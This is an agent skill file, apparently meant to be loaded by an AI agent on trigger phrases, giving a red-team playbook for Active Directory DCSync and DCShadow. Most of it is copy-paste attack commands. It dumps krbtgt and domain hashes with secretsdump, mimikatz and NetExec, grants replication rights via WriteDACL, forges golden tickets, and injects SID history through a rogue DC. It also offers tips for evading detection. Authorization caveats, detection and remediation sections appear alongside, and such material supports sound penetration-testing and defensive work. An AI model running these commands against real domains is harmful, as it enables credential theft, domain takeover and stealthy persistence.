---
name: godmode-dcsync-dcshadow
description: "DCSync and DCShadow for authorized AD engagements: abuse directory replication (MS-DRSR DRSGetNCChanges) to extract krbtgt, Administrator, and any account's NT hash / Kerberos keys / supplemental credentials with secretsdump.py or mimikatz lsadump::dcsync, without running code on a DC. Covers the replication rights required (DS-Replication-Get-Changes / -All / -In-Filtered-Set), granting them via WriteDACL at the domain root, targeted single-account sync, DCShadow (register a rogue DC to push stealthy directory changes / SID history / primaryGroupID), and the krbtgt-to-golden-ticket handoff. Load when you have Domain Admin-equivalent or replication rights and need domain credentials."
version: "1.2.0"
last_verified: "2026-12-25"
category: active-directory
surface: "On-prem Active Directory (directory replication)"
severity: critical
difficulty: advanced
triggers:
  - "dcsync"
  - "dcshadow"
  - "secretsdump dcsync"
  - "lsadump dcsync"
  - "dump krbtgt hash"
  - "ds-replication-get-changes"
  - "replication rights abuse"
  - "extract ntds hashes"
tags:
  - active-directory
  - credential-access
  - replication
  - credential-dumping
mitre:
  - T1003.006
  - T1207
  - T1098
  - T1550.002
cwe:
  - CWE-269
  - CWE-284
tools:
  - impacket-secretsdump
  - mimikatz
  - netexec
  - bloodyAD
  - dacledit
prerequisites:
  - godmode-rules-of-engagement
  - godmode-ad-recon
related:
  - godmode-ad-acl-abuse
  - godmode-ad-persistence
  - godmode-delegation-abuse
  - godmode-adcs-abuse
  - godmode-netexec
authorization: required
sources:
  - title: "The Hacker Recipes — DCSync"
    url: "https://www.thehacker.recipes/ad/movement/credentials/dumping/dcsync"
    kind: research
  - title: "MITRE ATT&CK — OS Credential Dumping: DCSync (T1003.006)"
    url: "https://attack.mitre.org/techniques/T1003/006/"
    kind: standard
  - title: "MITRE ATT&CK — Rogue Domain Controller / DCShadow (T1207)"
    url: "https://attack.mitre.org/techniques/T1207/"
    kind: standard
  - title: "Impacket secretsdump.py"
    url: "https://github.com/fortra/impacket/blob/master/examples/secretsdump.py"
    kind: tool
  - title: "DCShadow — Benjamin Delpy / Vincent Le Toux"
    url: "https://www.dcshadow.com/"
    kind: research
  - title: "harmj0y — Mimikatz DCSync Usage, Exploitation, and Detection"
    url: "https://blog.harmj0y.net/redteaming/mimikatz-dcsync-usage-exploitation-and-detection/"
    kind: research
  - title: "HackTricks — DCSync"
    url: "https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/dcsync"
    kind: research
---

# DCSync & DCShadow — Replication Abuse

Domain Controllers replicate directory data using MS-DRSR. **DCSync** impersonates a DC and asks a real DC for an account's secrets (`DRSGetNCChanges`) — pulling NT hashes, Kerberos keys (including **krbtgt**), and supplemental credentials **without running code on the DC** and without touching NTDS.dit on disk. **DCShadow** goes further: it registers a *rogue* DC long enough to **push** changes into the directory (SID history, group membership, ACLs) that replicate domain-wide while largely evading DC-side logging. Both require replication rights — normally Domain Admins, but any principal granted `DS-Replication-Get-Changes` / `-All` (often via a loose ACL) can DCSync.

> **Authorization:** DCSync of krbtgt enables golden-ticket domain persistence; DCShadow writes directly into the directory. These are top-of-impact, and DCShadow changes must be reverted precisely. Only run in written scope, pull the minimum accounts needed to prove impact, and coordinate krbtgt handling with the client. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Confirm you have replication rights** — Domain Admin / Enterprise Admin, or an account with `DS-Replication-Get-Changes[-All]` (check BloodHound "DCSync" edge).
2. **Targeted DCSync first** — pull *one* high-value hash (krbtgt or Administrator) to prove it, not the whole domain.
3. **Full dump only if in scope** — all domain hashes for cracking/analysis.
4. **Use the hash** — Pass-the-Hash as Administrator, or forge a golden ticket from krbtgt (→ `godmode-ad-persistence`).
5. **DCShadow** only for advanced stealthy-change scenarios (SID history injection) with explicit approval; **revert** every change.
6. **Report** the replication-rights exposure (if via ACL) and krbtgt reset guidance.

---

## Prerequisites — Replication Rights

DCSync needs these extended rights on the **domain object** (`DC=domain,DC=local`):

- `DS-Replication-Get-Changes` (GUID `1131f6aa-...`)
- `DS-Replication-Get-Changes-All` (GUID `1131f6ad-...`)
- (`DS-Replication-Get-Changes-In-Filtered-Set` for some RODC/filtered scenarios)

Domain Admins / Enterprise Admins / Domain Controllers have them by default. **A common misconfiguration is a non-admin principal granted these** — check BloodHound for the `DCSync` / `GetChanges`+`GetChangesAll` edges to any node you own.

```powershell
# Who has replication rights? (PowerView)
Get-DomainObjectAcl -SearchBase "DC=domain,DC=local" -ResolveGUIDs |
  ?{ $_.ObjectAceType -match 'Replication-Get-Changes' } |
  select SecurityIdentifier,ObjectAceType
```

### Granting yourself DCSync via WriteDACL (chain from ACL abuse)

If you have **WriteDACL at the domain root** (`godmode-ad-acl-abuse`), grant yourself the replication rights, DCSync, then remove them.

```bash
# bloodyAD: grant DCSync to attacker, then dump, then revoke
bloodyAD -u attacker -p pass -d domain.local --host DC_IP add dcsync attacker
secretsdump.py 'domain.local/attacker:pass'@DC_IP -just-dc-user krbtgt
bloodyAD -u attacker -p pass -d domain.local --host DC_IP remove dcsync attacker
# Impacket dacledit equivalent (add DS-Replication-Get-Changes-All ACE)
dacledit.py -action write -rights DCSync -principal attacker -target-dn 'DC=domain,DC=local' \
  'domain.local/attacker:pass' -dc-ip DC_IP
```

---

## DCSync — Extracting Secrets

### Impacket secretsdump.py (Linux / remote — the standard)

```bash
# Targeted: pull ONLY krbtgt (minimal, proves the capability)
secretsdump.py 'domain.local/admin:Password!'@dc.domain.local -just-dc-user krbtgt
# Targeted: a specific account
secretsdump.py 'domain.local/admin:Password!'@DC_IP -just-dc-user Administrator
# Full domain hash dump (in-scope only) — NT hashes + Kerberos keys
secretsdump.py 'domain.local/admin:Password!'@DC_IP -just-dc
# With a hash (Pass-the-Hash) or Kerberos ticket instead of a password
secretsdump.py -hashes :<NTLM> 'domain.local/admin'@DC_IP -just-dc-user krbtgt
secretsdump.py -k -no-pass 'domain.local/admin'@dc.domain.local -just-dc
# Also pull history / cleartext (if reversible encryption) and NTDS extras
secretsdump.py ... -just-dc -history -pwd-last-set
```

Output per account: `user:RID:LMhash:NThash:::` plus `user:aes256-...`, `user:aes128-...`, `user:des-...` Kerberos keys. The **krbtgt** line is what you want for golden tickets; the **Administrator** / DA lines for immediate Pass-the-Hash.

### Mimikatz (Windows, domain context)

```
mimikatz # lsadump::dcsync /domain:domain.local /user:krbtgt
mimikatz # lsadump::dcsync /domain:domain.local /user:Administrator
mimikatz # lsadump::dcsync /domain:domain.local /all /csv        # whole domain (loud; in-scope only)
```

### NetExec (bulk / scriptable)

```bash
nxc smb dc.domain.local -u admin -p 'Password!' --ntds           # drsuapi DCSync method
nxc smb dc.domain.local -u admin -H <NTLM> --ntds --user krbtgt  # with a hash, single user
```

`nxc --ntds` uses the DRSUAPI (DCSync) method by default — no code execution on the DC, no NTDS.dit copy.

---

## From krbtgt to Golden Ticket (handoff)

Once you have the **krbtgt** NT hash (or AES key) and the **domain SID**, you can forge a golden ticket — a TGT for any user, valid until krbtgt is reset *twice*. This is domain persistence; the mechanics, OPSEC, and detection live in **`godmode-ad-persistence`**. The DCSync → krbtgt step is the bridge:

```bash
# You now have, from secretsdump:  krbtgt NT hash + aes256 key + domain SID
# Golden ticket (impacket) — forge, then use:  (details in godmode-ad-persistence)
ticketer.py -aesKey <krbtgt-aes256> -domain-sid S-1-5-21-... -domain domain.local administrator
```

Prefer the **AES256 key** over the RC4/NT hash for the golden ticket — RC4 golden tickets are a known detection signal (see `godmode-ad-persistence`).

---

## DCShadow — Pushing Stealthy Directory Changes

DCShadow registers a temporary rogue DC (creates an `nTDSDSA` object + SPNs), uses replication to **push** attacker-chosen attribute changes to a legitimate DC, then deregisters — so the change appears to arrive via normal replication and **does not generate the usual object-modification audit on the target DC**. Used to set **SID history**, `primaryGroupID`, group membership, or ACLs stealthily. Requires Domain Admin (two mimikatz sessions: one SYSTEM to register, one to push).

```
# Mimikatz, session 1 (SYSTEM) — stage the change (e.g. add Enterprise Admins SID to a user's sidHistory)
mimikatz # !+
mimikatz # !processtoken
mimikatz # lsadump::dcshadow /object:targetUser /attribute:sIDHistory /value:S-1-5-21-...-519
# Mimikatz, session 2 (Domain Admin) — push it
mimikatz # lsadump::dcshadow /push
```

**Cleanup is mandatory and precise:** DCShadow's registration objects must be removed and any injected attribute reverted. SID-history injection is powerful persistence — out of scope by default; get explicit written approval and revert immediately. See `godmode-ad-persistence`.

---

## Current Techniques & Recent CVEs

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| ongoing | **ACL-granted DCSync** — non-admin with `DS-Replication-Get-Changes-All` | Misconfigured domains | BloodHound DCSync edge; pull krbtgt without DA |
| ongoing | **`secretsdump -just-dc` via DRSUAPI** — no DC code-exec, no NTDS.dit copy | All DCs | the standard quiet method vs volume-shadow NTDS copy |
| ongoing | **AES-key golden tickets** from DCSync'd krbtgt | All domains | avoids RC4 golden-ticket detections |
| ongoing | **DCShadow SID-history push** | DA-level | T1207; evades target-DC modification auditing |
| 2025 | **dMSA key extraction as a replication-free secrets route** (BadSuccessor residual, CVE-2025-53779) — dump a predecessor's keys without DRSUAPI in a domain you already own | Windows Server 2025 dMSA | Akamai; complements DCSync when you want to avoid 4662 — see `godmode-delegation-abuse` |
| ongoing | **`-use-vss` / NTDS.dit copy fallback** when DRSUAPI DCSync is blocked/monitored | DC with local admin | louder on disk but avoids the 4662 replication signal; choose by what the client monitors |

DCSync/DCShadow are protocol-feature abuses, not patchable CVEs — detection + least privilege are the controls.

---

## Command Arsenal

The commands above cover the standard path. The **full, copy-paste command arsenal** — every DCSync route (secretsdump targeted/full/PtH/Kerberos/history, mimikatz, NetExec, NTDS.dit VSS fallback), replication-rights enumeration and the WriteDACL→grant→dump→revoke chain, DCShadow staging/push with cleanup, and the krbtgt→golden-ticket handoff — is in [`arsenal.md`](arsenal.md). Load it when you have replication rights or a WriteDACL edge at the domain root.

## Bypass Playbook / OPSEC

DCSync from a non-DC is a high-fidelity 4662 alert — the evasion game is minimizing what you pull, choosing DRSUAPI vs VSS by what the client monitors, AES-vs-RC4 golden-ticket hygiene, honeytoken-account awareness, and precise DCShadow revert. The full playbook — the targeted-vs-full decision, DRSUAPI/VSS trade-off, replication-source realism, AES-key golden tickets, canary-account avoidance, and tying each action to its 4662/DRSUAPI/4742-5141 observable — is in [`bypasses.md`](bypasses.md).

---

## Proving Impact (Safe PoC)

- Prove it by **DCSync'ing a single account** (krbtgt or Administrator) and showing the hash — not by dumping and cracking the entire domain.
- If the finding is **ACL-granted DCSync** (non-admin), that misconfiguration is itself the high-severity finding; demonstrate with one targeted sync and then **revoke** any right you added.
- Do **not** forge/use a golden ticket or inject SID history to "prove" domain takeover unless explicitly in scope — note the capability instead.
- Record the account used, the right path (DA vs ACL), and recommend a **double krbtgt reset** if krbtgt was exposed.

## Detection / Defender View

- **DCSync signal:** **Event 4662** on the domain object with the replication property-set GUIDs (`1131f6aa-9c07-11d1-f79f-00c04fc2dcd2` / `1131f6ad-...`) where the requesting account is **not a Domain Controller**. This is the canonical DCSync alert — a workstation or user account performing directory replication is almost never legitimate.
- **Network:** **DRSUAPI `DRSGetNCChanges` RPC** to a DC from a non-DC source IP; replication traffic should only flow between DCs.
- **DCShadow:** transient creation/removal of an `nTDSDSA` / server object and `GC/`/`E3514235-...` SPNs on a non-DC computer; Event **4742/5137/5141** for the rogue DC object lifecycle; sudden replication from an unexpected source. Changes that *bypass* 5136 on the target DC but appear in the directory are a DCShadow tell — hunt via replication-metadata anomalies.
- **Honeytoken:** a canary account that is *only* ever read via replication — any 4662 replication read of it from a non-DC fires.
- **Post-exposure:** monitor for **golden-ticket** usage (anomalous TGT lifetimes, `4769` for accounts with no preceding `4768`) if krbtgt was DCSync'd.

## Remediation

- **Least privilege on replication rights:** audit `DS-Replication-Get-Changes[-All]` on the domain object; remove any non-DC, non-essential principal. BloodHound and `Get-DomainObjectAcl` find them.
- **Tier 0 protection:** restrict Domain/Enterprise Admin membership; use PAWs; enable Protected Users.
- **Monitor 4662** for replication property GUIDs from non-DC accounts (highest-value AD detection) and DRSUAPI from non-DC hosts.
- **If krbtgt is exposed, reset it twice** (with replication convergence between resets) to invalidate golden tickets; rotate DA passwords.
- **DCShadow:** restrict who can create DC/`nTDSDSA` objects (default DA only); alert on rogue DC registration; **Microsoft Defender for Identity** detects DCSync/DCShadow (its predecessor, Advanced Threat Analytics/ATA, is retired — end of life January 2026 — so deploy Defender for Identity rather than ATA).

## Engagement Cheatsheet

```bash
# 1. Confirm rights (BloodHound DCSync edge, or ACL check)
# 2. Targeted PoC (one account)
secretsdump.py 'domain.local/admin:Password!'@dc.domain.local -just-dc-user krbtgt
#    with a hash:  secretsdump.py -hashes :<NTLM> 'domain.local/admin'@DC_IP -just-dc-user krbtgt
#    NetExec:      nxc smb dc -u admin -H <NTLM> --ntds --user krbtgt
# 3. Full dump (in scope only)
secretsdump.py 'domain.local/admin:Password!'@DC_IP -just-dc
# 4. ACL-granted path: grant -> dump -> REVOKE
bloodyAD -u attacker -p pass -d domain.local --host DC_IP add dcsync attacker
secretsdump.py 'domain.local/attacker:pass'@DC_IP -just-dc-user krbtgt
bloodyAD -u attacker -p pass -d domain.local --host DC_IP remove dcsync attacker
# 5. Handoff: krbtgt AES key -> golden ticket (see godmode-ad-persistence) — only if in scope
```

## Pitfalls & OPSEC

- **DCSync from a non-DC account is a loud, high-fidelity alert (4662).** Use a DA/DC-like context where possible, pull the minimum, and expect mature SOCs to catch it.
- **Prefer `-just-dc-user`** to pull one account — a full `-just-dc` is far noisier and a data-handling concern.
- **Use AES keys, not RC4/NT, for any golden ticket** — RC4 golden tickets are flagged.
- **DCShadow requires exact cleanup** — leaving rogue DC objects or injected SID history is both persistence and a glaring artifact; revert and verify replication converged.
- **Revoke ACL-granted DCSync rights** you added — don't leave replication rights on your account.
- **krbtgt exposure = recommend double reset** — a single reset doesn't invalidate existing golden tickets.
- **Clock skew / Kerberos auth** — `-k` needs a synced clock and a valid ccache.

## Key References

- ATT&CK: T1003.006 (DCSync), T1207 (Rogue DC / DCShadow), T1098, T1550.002 (Pass the Hash). CWE-269, CWE-284.
- The Hacker Recipes — DCSync — https://www.thehacker.recipes/ad/movement/credentials/dumping/dcsync
- harmj0y — Mimikatz DCSync usage, exploitation, detection — https://blog.harmj0y.net/redteaming/mimikatz-dcsync-usage-exploitation-and-detection/
- Impacket secretsdump.py — https://github.com/fortra/impacket
- DCShadow — https://www.dcshadow.com/
- HackTricks — DCSync — https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/dcsync
